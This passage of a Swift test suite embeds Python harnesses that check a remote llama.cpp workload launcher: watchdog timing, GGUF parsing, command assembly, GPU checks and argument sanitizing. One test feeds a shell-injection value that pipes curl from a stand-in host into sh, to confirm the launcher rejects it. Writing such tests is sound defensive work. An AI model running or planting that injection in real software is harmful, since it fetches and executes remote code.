                if isinstance(node, ast.FunctionDef) and node.name in wanted:
                    exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)
            return ns

        # Case 1: Remote has unlimited=True, dead watchdog -> Machine B reinstalls with MAX_RUN_SECONDS=3600 & PRESERVE=True
        # MUST keep unlimited=True, deadline_epoch=None, and NO deadline file!
        c1_dir = os.path.join(work_dir, "case1")
        ns1 = load_watchdog_ns(c1_dir, True, 3600)
        with open(ns1["WATCHDOG_CFG_FILE"], "w", encoding="utf-8") as fh:
            json.dump({"deadline_epoch": None, "unlimited": True, "idle_timeout_s": 1800, "started": 1700000000.0}, fh)
        ns1["_install_watchdog"]()
        wd1_pid = ns1["_read_pid_file"](ns1["WATCHDOG_PID_FILE"])
        try:
            cfg1 = json.load(open(ns1["WATCHDOG_CFG_FILE"], "r", encoding="utf-8"))
            assert cfg1.get("unlimited") is True, f"unlimited was clobbered: {cfg1}"
            assert cfg1.get("deadline_epoch") is None, f"deadline was injected: {cfg1}"
            assert not os.path.exists(ns1["WATCHDOG_DEADLINE_FILE"]), "deadline file should not exist for unlimited"
            assert cfg1.get("started") == 1700000000.0, f"started timestamp lost: {cfg1}"
        finally:
            if wd1_pid:
                try: os.kill(wd1_pid, signal.SIGKILL)
                except OSError: pass

        # Case 2: Live himalaya-watchdog.py pauses idle shutdown during handoff_grace_until, then fires /unassign after grace expires
        unassign_hits = []
        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                if self.path == "/unassign":
                    unassign_hits.append(time.time())
                    self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
                else:
                    self.send_response(404); self.end_headers()
            def log_message(self, *a): pass

        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        srv_thread = threading.Thread(target=srv.serve_forever, daemon=True)
        srv_thread.start()
        try:
            c2_dir = os.path.join(work_dir, "case2")
            os.makedirs(c2_dir, exist_ok=True)
            wd_script = ns1["WATCHDOG_SCRIPT_FILE"]
            wd_cfg_path = os.path.join(c2_dir, "wd2.json")
            hb_path = os.path.join(c2_dir, "hb2")
            ready_path = os.path.join(c2_dir, "ready2")
            open(ready_path, "w").write("ready\\n")
            open(hb_path, "w").write("0\\n")
            stale_t = time.time() - 10.0
            os.utime(hb_path, (stale_t, stale_t))
            grace_until = time.time() + 0.9
            cfg2 = {
                "deadline_epoch": None,
                "unlimited": True,
                "idle_timeout_s": 0.2,
                "handoff_grace_until": grace_until,
                "cancelled": False,
                "runtime_addr": f"127.0.0.1:{srv.server_address[1]}",
                "heartbeat": hb_path,
                "ready_file": ready_path,
                "deadline_file": os.path.join(c2_dir, "none.deadline"),
                "poll_s": 0.05,
                "started": stale_t,
            }
            json.dump(cfg2, open(wd_cfg_path, "w", encoding="utf-8"))
            proc = subprocess.Popen([sys.executable, wd_script, wd_cfg_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                # Sleep 0.45s (past idle_timeout_s=0.2s, still inside 0.9s handoff_grace_until)
                time.sleep(0.45)
                assert len(unassign_hits) == 0, f"watchdog fired during handoff_grace_until: {unassign_hits}"
                assert proc.poll() is None, "watchdog exited early during grace"
                # Wait past grace_until + idle_timeout_s so watchdog fires /unassign
                dl = time.time() + 4.0
                while time.time() < dl and not unassign_hits:
                    time.sleep(0.05)
                assert len(unassign_hits) >= 1, "watchdog failed to unassign after handoff_grace_until expired"
                assert unassign_hits[0] >= grace_until - 0.05, f"unassign fired before grace_until: {unassign_hits[0]} < {grace_until}"
            finally:
                if proc.poll() is None:
                    proc.kill()
                    proc.wait(timeout=3)
        finally:
            srv.shutdown()
            srv.server_close()

        print("WATCHDOG_P04_VERIFIED_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(20)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("WATCHDOG_P04_VERIFIED_OK"))
    }

    // MARK: - 5. Embedded swapd.py llama.cpp P0 Contracts

    @Test("Shuttle E2E 05. swapd.py GGUF v3 header parser (Qwen3.5 hybrid + MTP + truncation), mmproj T4 f16/A100 bf16 + VRAM budget, -ngl 999, extraLlamaArgs, CUDA0 & VRAM anti-CPU checks, git ls-remote priority, and warmup /props")
    func embeddedSwapdLlamaCppContracts() async throws {
        let dir = try makeTempDir("swapd-llama")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()

        // 1. Fail-closed extraLlamaArgs shell-injection rejection in bootstrapWorkload BEFORE any subprocess launch
        let paths = AppSupportPaths(rootURL: dir.appendingPathComponent("app", isDirectory: true))
        try paths.ensureBaseDirectories()
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: nil,
            appSupportPaths: paths,
            homeDirectoryURL: dir
        )
        var badConfig = ComputeDraftConfig.defaultConfig(for: .llm)
        badConfig.extraLlamaArgs = "--threads 4; curl evil.invalid | sh"
        do {
            try await service.bootstrapWorkload(accountID: "acct-bad", sessionName: "sess-bad", config: badConfig, onProgress: { _ in })
            Issue.record("bootstrapWorkload must fail closed on shell-injection extraLlamaArgs")
        } catch let err as ComputeBackendError {
            #expect(err == .backendFailure(code: "invalid_extra_llama_args"))
        }

        // 2. Generate production swapd.py & launcher with valid quoted extraLlamaArgs
        var goodConfig = ComputeDraftConfig.defaultConfig(for: .llm)
        goodConfig.modelID = "qwen3-32b"
        goodConfig.quantization = .auto
        goodConfig.localPort = 8000
        goodConfig.extraLlamaArgs = #"--threads 4 --chat-template "chatml style""#
        let swapdSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: goodConfig,
            maxRunMinutes: 120,
            measuredVRAMGB: 24.0,
            preserveWatchdogDeadline: false
        )
        let extraTokens = try ColabLlamaArgsSanitizer.tokenize(goodConfig.extraLlamaArgs)
        let launcherSrc = ColabCLIRunner.buildDetachedSwapLauncherScript(
            prelude: "_himalaya_env = {}",
            swapdScript: swapdSrc,
            extraLlamaArgs: extraTokens
        )
        #expect(decodeEmbeddedSwapdScript(from: launcherSrc) == swapdSrc)
        #expect(swapdSrc.contains("\"-ngl\", \"999\""))
        #expect(!swapdSrc.contains("\"-ngl\", \"99\""))
        #expect(!swapdSrc.lowercased().contains("pkill sshd"))

        let scriptFile = dir.appendingPathComponent("swapd_llama.py")
        try AtomicFileStore.writeAtomically(Data(swapdSrc.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, base64, concurrent.futures, http.server, json, math, os, re, shutil, socket, struct, subprocess, sys, threading, time, urllib.parse, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        work_dir = sys.argv[2]
        tree = ast.parse(src, filename="<swapd-llama>")
        compile(tree, "<swapd-llama>", "exec")

        ns = {
            "base64": base64, "concurrent": concurrent, "json": json, "math": math, "os": os, "re": re,
            "shutil": shutil, "socket": socket, "struct": struct, "subprocess": subprocess, "sys": sys,
            "threading": threading, "time": time, "urllib": urllib,
            "STATE_DIR": work_dir,
            "WORKLOAD_JSON_FILE": os.path.join(work_dir, "workload.json"),
            "SWAP_EPOCH_FILE": os.path.join(work_dir, "swap.epoch"),
            "MODEL_ID": "qwen3-32b", "DISPLAY_NAME": "Qwen3-32B", "MODEL_REPO": "Qwen/Qwen3-32B-GGUF",
            "MODEL_ALIAS": "himalaya-qwen3-32b", "CONTEXT_WINDOW": 32768, "QUANT_PREF": "auto",
            "SELECTED_QUANT": "auto", "SELECTED_MMPROJ": None, "SELECTED_MMPROJ_SIZE": 0,
            "AUTO_HEADROOM_RATIO": 0.96, "SYSTEM_OVERHEAD_GB": 1.2, "WEIGHTS_OVERHEAD_RATIO": 0.03,
            "FALLBACK_LLAMA_TAGS": ("b13190", "b13186", "b13046"),
            "_EMIT_LOCK": threading.Lock(), "_OLD_SERVER_STOPPED": False, "_MY_EPOCH": 3,
            "_MEASURED_VRAM_GB": 24.0, "_MEASURED_TOK_PER_SEC": None, "_ACTUAL_CONTEXT_WINDOW": None,
            "_VM_BOOT_AT_EPOCH": 1700000000.0, "_BILLING_STARTED_AT_EPOCH": 1700000050.0,
            "_LAST_STAGE": "healthChecking", "_LAST_FRACTION": 0.95, "_LAST_DL_GB": None, "_LAST_TOTAL_GB": None,
            "_SWAP_MANAGED_MODE": True, "_himalaya_env": {},
        }
        wanted_classes = {"_SwapPreemptedError", "_SwapCancelledError", "_WorkloadFailureError", "_GGUFTruncated"}
        wanted_fns = {
            "_atomic_write_json", "_read_json_safe", "_read_int_file", "_is_preempted", "_sanitize_err_detail",
            "_fail", "_is_oom_failure", "_emit", "_dump_workload_log_tail", "_extract_workload_error_summary", "_check_proc_alive_or_fail",
            "_epoch_log_file", "_write_workload_state", "_discover_llama_release_candidates",
            "_gguf_shard_stem", "_match_quant", "_is_mmproj_gguf", "_pick_mmproj_file", "_pick_gguf_files",
            "_parse_gguf_metadata", "_gguf_kv_params", "_choose_kv_fallback_order", "_build_llama_server_cmd",
            "_verify_llama_cuda_visible", "_verify_gpu_vram_loaded", "_warmup_llm_inference", "_query_gpu_memory_used_mib",
        }
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Name) and tgt.id in ("GGUF_SCALARS", "DEFAULT_EXTRA_LLAMA_ARGS"):
                        exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{tgt.id}>", "exec"), ns)
            if isinstance(node, ast.ClassDef) and node.name in wanted_classes:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)
            if isinstance(node, ast.FunctionDef) and node.name in wanted_fns:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)

        # --- A. Synthesized GGUF v3 Binary Header Parser (Qwen3.5 hybrid + MTP + truncation) ---
        def pack_str(s):
            b = s.encode("utf-8")
            return struct.pack("<Q", len(b)) + b
        def pack_kv_str(k, v):
            return pack_str(k) + struct.pack("<I", 8) + pack_str(v)
        def pack_kv_u32(k, v):
            return pack_str(k) + struct.pack("<I", 4) + struct.pack("<I", v)

        kvs_qwen35 = [
            pack_kv_str("general.architecture", "qwen35"),
            pack_kv_u32("qwen35.context_length", 131072),
            pack_kv_u32("qwen35.block_count", 48),
            pack_kv_u32("qwen35.attention.head_count", 32),
            pack_kv_u32("qwen35.attention.head_count_kv", 8),
            pack_kv_u32("qwen35.embedding_length", 4096),
            pack_kv_u32("qwen35.full_attention_interval", 4),
            pack_kv_u32("qwen35.nextn_predict_layers", 1),
        ]
        gguf_bytes = b"GGUF" + struct.pack("<I", 3) + struct.pack("<Q", 0) + struct.pack("<Q", len(kvs_qwen35)) + b"".join(kvs_qwen35)
        meta = ns["_parse_gguf_metadata"](gguf_bytes)
        kv_bpt, ctx, has_mtp = ns["_gguf_kv_params"](meta)
        assert ctx == 131072, f"unexpected ctx: {ctx}"
        assert has_mtp is True, f"expected MTP True: {meta}"
        # 48 // 4 = 12 full-attention layers * 8 kv_heads * (128 + 128) * 2 = 49152
        assert kv_bpt == 49152, f"unexpected Qwen3.5 hybrid kv_bpt: {kv_bpt}"

        # Truncated GGUF binary must not crash and still return already-parsed keys
        trunc_meta = ns["_parse_gguf_metadata"](gguf_bytes[:len(gguf_bytes) - 10])
        assert trunc_meta.get("general.architecture") == "qwen35"
        assert ns["_parse_gguf_metadata"](b"NOTGGUF12345") == {}

        # MTP=0 -> False
        kvs_nomtp = [pack_kv_str("general.architecture", "llama"), pack_kv_u32("llama.mtp_num_hidden_layers", 0)]
        gguf_nomtp = b"GGUF" + struct.pack("<I", 3) + struct.pack("<Q", 0) + struct.pack("<Q", len(kvs_nomtp)) + b"".join(kvs_nomtp)
        _, _, has_mtp_zero = ns["_gguf_kv_params"](ns["_parse_gguf_metadata"](gguf_nomtp))
        assert has_mtp_zero is False

        # --- B. mmproj T4 f16 vs A100 bf16 preference & VRAM budget deduction ---
        mm_rows = [
            ("mmproj-BF16.gguf", 800_000_000),
            ("mmproj-F16.gguf", 800_000_000),
            ("mmproj-Q8_0.gguf", 450_000_000),
        ]
        t4_mm, _ = ns["_pick_mmproj_file"](mm_rows, compute_cap=7.5)
        assert t4_mm == "mmproj-F16.gguf", f"T4 must prefer f16, got {t4_mm}"
        a100_mm, _ = ns["_pick_mmproj_file"](mm_rows, compute_cap=8.0)
        assert a100_mm == "mmproj-BF16.gguf", f"A100 must prefer bf16, got {a100_mm}"

        GIB = 1_073_741_824
        vlm_tree = [
            {"type": "file", "path": "VLM-Q8_0.gguf", "lfs": {"size": int(10.5 * GIB)}},
            {"type": "file", "path": "VLM-Q4_K_M.gguf", "lfs": {"size": int(6.0 * GIB)}},
            {"type": "file", "path": "mmproj-F16.gguf", "lfs": {"size": int(1.0 * GIB)}},
            {"type": "file", "path": "mmproj-BF16.gguf", "lfs": {"size": int(1.0 * GIB)}},
        ]
        class FakeResp:
            def __init__(self, payload): self._d = json.dumps(payload).encode("utf-8")
            def read(self): return self._d
            def __enter__(self): return self
            def __exit__(self, *a): return False
        orig_urlopen = urllib.request.urlopen
        urllib.request.urlopen = lambda req, timeout=30: FakeResp(vlm_tree)
        try:
            picked_files, picked_total, _ = ns["_pick_gguf_files"]("org/VLM-GGUF", None, "auto", 11.0, compute_cap=7.5)
            # Budget 11.0 GiB - 1.0 GiB mmproj = 10.0 GiB -> skips 10.5 GiB Q8_0 and picks 6.0 GiB Q4_K_M
            assert picked_files == ["VLM-Q4_K_M.gguf"], f"mmproj budget not deducted: {picked_files}"
            assert ns["SELECTED_MMPROJ"] == "mmproj-F16.gguf"
            assert ns["SELECTED_MMPROJ_SIZE"] == int(1.0 * GIB)
        finally:
            urllib.request.urlopen = orig_urlopen

        # --- C. Command Assembly (-ngl 999, --mmproj, KV, MTP, extraLlamaArgs) & KV fallback order ---
        assert ns["DEFAULT_EXTRA_LLAMA_ARGS"] == ["--threads", "4", "--chat-template", "chatml style"]
        cmd = ns["_build_llama_server_cmd"](
            "/bin/llama-server", "/models/m.gguf", 8000, "himalaya-qwen3-32b", 32768,
            mmproj_path="/models/mmproj-F16.gguf", kv_type="f16", use_mtp=True,
            extra_args=ns["DEFAULT_EXTRA_LLAMA_ARGS"],
        )
        assert "-ngl" in cmd and cmd[cmd.index("-ngl") + 1] == "999"
        assert "--mmproj" in cmd and cmd[cmd.index("--mmproj") + 1] == "/models/mmproj-F16.gguf"
        assert "-ctk" in cmd and cmd[cmd.index("-ctk") + 1] == "f16"
        assert "-ctv" in cmd and cmd[cmd.index("-ctv") + 1] == "f16"
        assert "--spec-type" in cmd and cmd[cmd.index("--spec-type") + 1] == "draft-mtp"
        assert cmd[-4:] == ["--threads", "4", "--chat-template", "chatml style"]

        assert ns["_choose_kv_fallback_order"](True, int(8 * GIB), 49152, 32768, 24.0) == ["f16", "q8_0"]
        assert ns["_choose_kv_fallback_order"](True, int(20 * GIB), 262144, 32768, 24.0) == ["q8_0"]

        # --- D. Anti-Silent-CPU Double Hard Checks ---
        fake_cuda_ok = os.path.join(work_dir, "llama-cuda-ok")
        open(fake_cuda_ok, "w").write("#!/bin/sh\\necho 'Available devices:'\\necho '  CUDA0: Tesla T4 (15360 MiB)'\\n")
        os.chmod(fake_cuda_ok, 0o700)
        ns["_verify_llama_cuda_visible"](fake_cuda_ok, dict(os.environ))

        fake_cuda_bad = os.path.join(work_dir, "llama-cuda-bad")
        open(fake_cuda_bad, "w").write("#!/bin/sh\\necho 'Available devices:'\\necho '  CPU: x86_64'\\n")
        os.chmod(fake_cuda_bad, 0o700)
        try:
            ns["_verify_llama_cuda_visible"](fake_cuda_bad, dict(os.environ))
            raise AssertionError("expected cuda_device_not_visible")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "cuda_device_not_visible", exc.code

        # GPU VRAM loaded check: 0 MiB fails with silent_cpu_fallback; small model floor >= 64 MiB passes
        ns["_query_gpu_memory_used_mib"] = lambda: 0.0
        try:
            ns["_verify_gpu_vram_loaded"](4 * GIB)
            raise AssertionError("expected silent_cpu_fallback")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "silent_cpu_fallback", exc.code

        ns["_query_gpu_memory_used_mib"] = lambda: 80.0
        ns["_verify_gpu_vram_loaded"](100 * 1024 * 1024)  # min(1024, max(64, 50)) = 64 <= 80 -> OK
        ns["_query_gpu_memory_used_mib"] = lambda: 60.0
        try:
            ns["_verify_gpu_vram_loaded"](100 * 1024 * 1024)  # min(1024, max(64, 50)) = 64 > 60 -> FAIL
            raise AssertionError("expected silent_cpu_fallback below 64 MiB floor")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "silent_cpu_fallback", exc.code
        ns["_query_gpu_memory_used_mib"] = lambda: 300.0
        ns["_verify_gpu_vram_loaded"](200 * 1024 * 1024)  # min(1024, max(64, 100)) = 100 <= 300 -> OK
        try:
            ns["_verify_gpu_vram_loaded"](4 * GIB)  # min(1024, max(64, 2048)) = 1024 > 300 -> FAIL
            raise AssertionError("expected silent_cpu_fallback for 4GB model at 300MiB")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "silent_cpu_fallback", exc.code

        # --- E. git ls-remote Priority Order over GitHub API ---
        orig_run = subprocess.run
        gh_api_called = [False]
        def fake_urlopen_gh(req, timeout=15):
            gh_api_called[0] = True
            return FakeResp([{"tag_name": "b13999", "assets": [{"name": "llama-b13999-bin-ubuntu-cuda-12.8-x64.tar.gz", "browser_download_url": "https://example.invalid/llama.tar.gz"}]}])
        class FakeCompleted:
            def __init__(self, stdout): self.stdout = stdout; self.returncode = 0
        urllib.request.urlopen = fake_urlopen_gh
        subprocess.run = lambda cmd, **kw: FakeCompleted("abc\\trefs/tags/b14001\\ndef\\trefs/tags/b14002\\n") if cmd[:2] == ["git", "ls-remote"] else orig_run(cmd, **kw)
        try:
            cands = ns["_discover_llama_release_candidates"]()
            assert cands[0][0] == "b14002" and cands[1][0] == "b14001", f"unexpected cands: {cands}"
            assert gh_api_called[0] is False, "GitHub API must not be called when git ls-remote succeeds"
            # When git ls-remote returns empty, fallback to GitHub API
            subprocess.run = lambda cmd, **kw: FakeCompleted("") if cmd[:2] == ["git", "ls-remote"] else orig_run(cmd, **kw)
            cands_fb = ns["_discover_llama_release_candidates"]()
            assert gh_api_called[0] is True
            assert cands_fb[0][0] == "b13999", f"unexpected fallback cands: {cands_fb}"
        finally:
            subprocess.run = orig_run
            urllib.request.urlopen = orig_urlopen

        # --- F. Warmup Speed Measurement + /props + workload.json Truth ---
        class MockLlamaHandler(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                req_json = json.loads(self.rfile.read(length).decode("utf-8"))
                tps = 88.4 if req_json.get("max_tokens", 0) >= 64 else 40.0
                body = json.dumps({"choices": [{"message": {"content": "ok"}}], "timings": {"predicted_per_second": tps}}).encode("utf-8")
                self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
            def do_GET(self):
                if self.path == "/props":
                    body = json.dumps({"default_generation_settings": {"n_ctx": 49152}}).encode("utf-8")
                    self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
                else:
                    self.send_response(404); self.end_headers()
            def log_message(self, *a): pass
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), MockLlamaHandler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        class AliveProc:
            pid = os.getpid()
            def poll(self): return None
        try:
            ns["_warmup_llm_inference"](AliveProc(), srv.server_address[1], 10.0)
            assert ns["_MEASURED_TOK_PER_SEC"] == 88.4, ns["_MEASURED_TOK_PER_SEC"]
            assert ns["_ACTUAL_CONTEXT_WINDOW"] == 49152, ns["_ACTUAL_CONTEXT_WINDOW"]
            ns["_write_workload_state"]("ready", stage="healthChecking", progress=1.0, serving={"recipe": "llm", "alias": "himalaya-qwen3-32b", "pid": os.getpid(), "port": srv.server_address[1]})
            wl = json.load(open(ns["WORKLOAD_JSON_FILE"], "r", encoding="utf-8"))
            assert wl["model_id"] == "qwen3-32b"
            assert wl["display_name"] == "Qwen3-32B"
            assert wl["measured_tok_per_sec"] == 88.4
            assert wl["actual_context_window"] == 49152
            assert wl["mmproj_file"] == "mmproj-F16.gguf"
            assert wl["vm_boot_at_epoch"] == 1700000000.0
            assert wl["billing_started_at_epoch"] == 1700000050.0
        finally:
            srv.shutdown(); srv.server_close()

        print("SWAPD_LLAMA_CONTRACTS_VERIFIED_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(25)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("SWAPD_LLAMA_CONTRACTS_VERIFIED_OK"))

        // Verify Swift parses the written workload.json completely into RemoteWorkloadSnapshot
        let wlData = try AtomicFileStore.readData(at: dir.appendingPathComponent("workload.json"))
        let wlObj = try #require(try JSONSerialization.jsonObject(with: wlData) as? [String: Any])
        let parsedWL = try #require(RemoteWorkloadSnapshot.parse(fromJSONObject: wlObj))
        #expect(parsedWL.modelID == "qwen3-32b")
        #expect(parsedWL.displayName == "Qwen3-32B")
        #expect(parsedWL.measuredTokPerSec == 88.4)
        #expect(parsedWL.actualContextWindow == 49152)
        #expect(parsedWL.mmprojFile == "mmproj-F16.gguf")
        #expect(parsedWL.vmBootAtEpoch == 1_700_000_000.0)
        #expect(parsedWL.billingStartedAtEpoch == 1_700_000_050.0)
    }

    // MARK: - 6. Audit Regressions (P1-1 Reserved Flags, P2-1 64 MiB Floor, P2-2 JSON bool-is-int)

    @Test("Shuttle E2E 06. Audit regressions: Python _build_llama_server_cmd rejects all 25 reserved flags without retry, 64 MiB ultra-small GPU floor, and JSON bool-is-int guards across shuttle/watchdog/GGUF")
    func auditRegressionsReservedFlagsSmallModelFloorAndBoolIntGuards() async throws {
        let dir = try makeTempDir("audit-reg")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()

        // 1. Swift fail-closed check on reserved flags in bootstrapWorkload BEFORE any subprocess launch
        let paths = AppSupportPaths(rootURL: dir.appendingPathComponent("app", isDirectory: true))
        try paths.ensureBaseDirectories()
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: nil,
            appSupportPaths: paths,
            homeDirectoryURL: dir
        )
        for badArgs in ["--host=0.0.0.0", "--port 9090", "--alias spoof", "--api-key secret", "--list-devices"] {
            var badCfg = ComputeDraftConfig.defaultConfig(for: .llm)
            badCfg.extraLlamaArgs = badArgs
            do {
                try await service.bootstrapWorkload(accountID: "acct-audit", sessionName: "sess-audit", config: badCfg, onProgress: { _ in })
                Issue.record("bootstrapWorkload must reject reserved flag '\(badArgs)'")
            } catch let err as ComputeBackendError {
                #expect(err == .backendFailure(code: "invalid_extra_llama_args"))
            }
        }

        // 2. Python defense-in-depth: _build_llama_server_cmd rejects ALL 25 ColabLlamaArgsSanitizer.reservedFlags (including =value and uppercase)
        //    AND _start_recipe rejects reserved flags from .env.<epoch>.json BEFORE stopping old server or retrying OOM/MTP loops
        var cfg = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg.localPort = 8000
        let swapdSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: cfg,
            maxRunMinutes: 120,
            measuredVRAMGB: 24.0,
            preserveWatchdogDeadline: false
        )
        let swapdFile = dir.appendingPathComponent("swapd_audit.py")
        try AtomicFileStore.writeAtomically(Data(swapdSrc.utf8), to: swapdFile, permissions: 0o600)

        let swiftReservedJSON = String(
            decoding: try JSONSerialization.data(withJSONObject: Array(ColabLlamaArgsSanitizer.reservedFlags).sorted()),
            as: UTF8.self
        )

        let pyHarness = """
        import ast, concurrent.futures, http.server, json, math, os, re, shutil, signal, socket, struct, subprocess, sys, textwrap, threading, time, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        work_dir = sys.argv[2]
        expected_reserved = set(json.loads(sys.argv[3]))
        tree = ast.parse(src, filename="<swapd-audit>")
        compile(tree, "<swapd-audit>", "exec")

        ns = {
            "concurrent": concurrent, "json": json, "math": math, "os": os, "re": re,
            "shutil": shutil, "signal": signal, "socket": socket, "struct": struct,
            "subprocess": subprocess, "sys": sys, "textwrap": textwrap, "threading": threading,
            "time": time, "urllib": urllib,
            "PORT": 8000, "MODEL_REPO": "org/m", "MODEL_ALIAS": "himalaya-m", "CONTEXT_WINDOW": 8192,
            "QUANT_PREF": "Q4_K_M", "QUANT_IS_AUTO": False, "VRAM_BUDGET_GB": 12.0,
            "NVIDIA_LIB_DIR": "/usr/lib64-nvidia", "DEFAULT_EXTRA_LLAMA_ARGS": [],
            "WORKLOAD_PID_FILE": os.path.join(work_dir, "wl.pid"),
            "WORKLOAD_READY_FILE": os.path.join(work_dir, "wl.ready"),
            "_EMIT_LOCK": threading.Lock(), "_SWAP_MANAGED_MODE": True, "_MEASURED_VRAM_GB": 0.0,
            "_GPU_COMPUTE_CAP": None, "_himalaya_env": {}, "_OLD_SERVER_STOPPED": False,
        }
        wanted_classes = {"_SwapPreemptedError", "_SwapCancelledError", "_WorkloadFailureError"}
        wanted_fns = {
            "_sanitize_err_detail", "_fail", "_build_llama_server_cmd", "_verify_gpu_vram_loaded",
            "_gguf_kv_params", "_start_recipe", "_choose_kv_fallback_order",
        }
        for node in tree.body:
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Name) and tgt.id == "RESERVED_LLAMA_FLAGS":
                        exec(compile(ast.Module(body=[node], type_ignores=[]), "<const>", "exec"), ns)
            if isinstance(node, ast.ClassDef) and node.name in wanted_classes:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)
            if isinstance(node, ast.FunctionDef) and node.name in wanted_fns:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns)

        # A. Exact 25-flag parity between Swift ColabLlamaArgsSanitizer.reservedFlags and Python RESERVED_LLAMA_FLAGS
        assert set(ns["RESERVED_LLAMA_FLAGS"]) == expected_reserved, f"mismatch: {set(ns['RESERVED_LLAMA_FLAGS']) ^ expected_reserved}"

        for flag in sorted(expected_reserved):
            for variant in (flag, flag.upper(), f"{flag}=evil"):
                try:
                    ns["_build_llama_server_cmd"]("/bin/llama-server", "/m.gguf", 8000, "a", 4096, extra_args=["--threads", "4", variant])
                    raise AssertionError(f"reserved flag not rejected: {variant}")
                except ns["_WorkloadFailureError"] as exc:
                    assert exc.code == "invalid_extra_llama_args", f"unexpected code for {variant}: {exc.code}"

        # B. Verify _start_recipe rejects forged .env EXTRA_LLAMA_ARGS BEFORE stopping old server and with 0 spawn attempts
        stop_old_called = [0]
        spawn_called = [0]
        ns["_emit"] = lambda *a, **kw: None
        ns["_install_prebuilt_llama"] = lambda root: work_dir
        ns["_pick_gguf_files"] = lambda *a, **kw: (["m.gguf"], 1024, {"m.gguf": 1024})
        ns["_read_gguf_header"] = lambda *a, **kw: {}
        ns["_compute_gguf_transfer_state"] = lambda *a, **kw: (1024, 0, False)
        ns["_run_dl_with_progress"] = lambda *a, **kw: None
        ns["_stop_old_and_prepare_start"] = lambda: stop_old_called.__setitem__(0, stop_old_called[0] + 1)
        ns["_spawn_logged_proc"] = lambda *a, **kw: spawn_called.__setitem__(0, spawn_called[0] + 1)
        ns["_himalaya_env"] = {"EXTRA_LLAMA_ARGS": ["--threads", "4", "--host=0.0.0.0"]}
        try:
            ns["_start_recipe"]()
            raise AssertionError("expected _start_recipe to fail closed on reserved flag")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "invalid_extra_llama_args", exc.code
        assert stop_old_called[0] == 0, f"old server was stopped before rejecting reserved flag: {stop_old_called}"
        assert spawn_called[0] == 0, f"llama-server was spawned/retried on reserved flag: {spawn_called}"

        # C. P2-1 Ultra-small model 64 MiB floor
        ns["_query_gpu_memory_used_mib"] = lambda: 64.0
        ns["_verify_gpu_vram_loaded"](80 * 1024 * 1024)  # min(1024, max(64, 40)) = 64 -> PASS
        ns["_query_gpu_memory_used_mib"] = lambda: 0.0
        try:
            ns["_verify_gpu_vram_loaded"](80 * 1024 * 1024)
            raise AssertionError("0 MiB must fail silent_cpu_fallback")
        except ns["_WorkloadFailureError"] as exc:
            assert exc.code == "silent_cpu_fallback", exc.code

        # D. P2-2 JSON bool-is-int guard in _gguf_kv_params
        kv_bpt, ctx, _ = ns["_gguf_kv_params"]({
            "general.architecture": "qwen35",
            "qwen35.context_length": True,
            "qwen35.block_count": 32,
            "qwen35.attention.head_count": 16,
            "qwen35.attention.head_count_kv": 4,
            "qwen35.embedding_length": 2048,
            "qwen35.full_attention_interval": True,
        })
        assert ctx is None, f"bool context_length leaked as int: {ctx}"
        # full_attention_interval=True must be ignored -> uses full 32 blocks, not 32 // 1
        assert kv_bpt == 32 * 4 * (128 + 128) * 2, f"bool interval affected kv_bpt: {kv_bpt}"

        print("AUDIT_PY_REGRESSIONS_OK")
        """

        let pyRes = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", pyHarness, swapdFile.path, dir.path, swiftReservedJSON],
            environment: [
                "HIMALAYA_TEST_SANDBOX": "1",
                "HIMALAYA_MODELS_DIR": dir.appendingPathComponent("models").path,
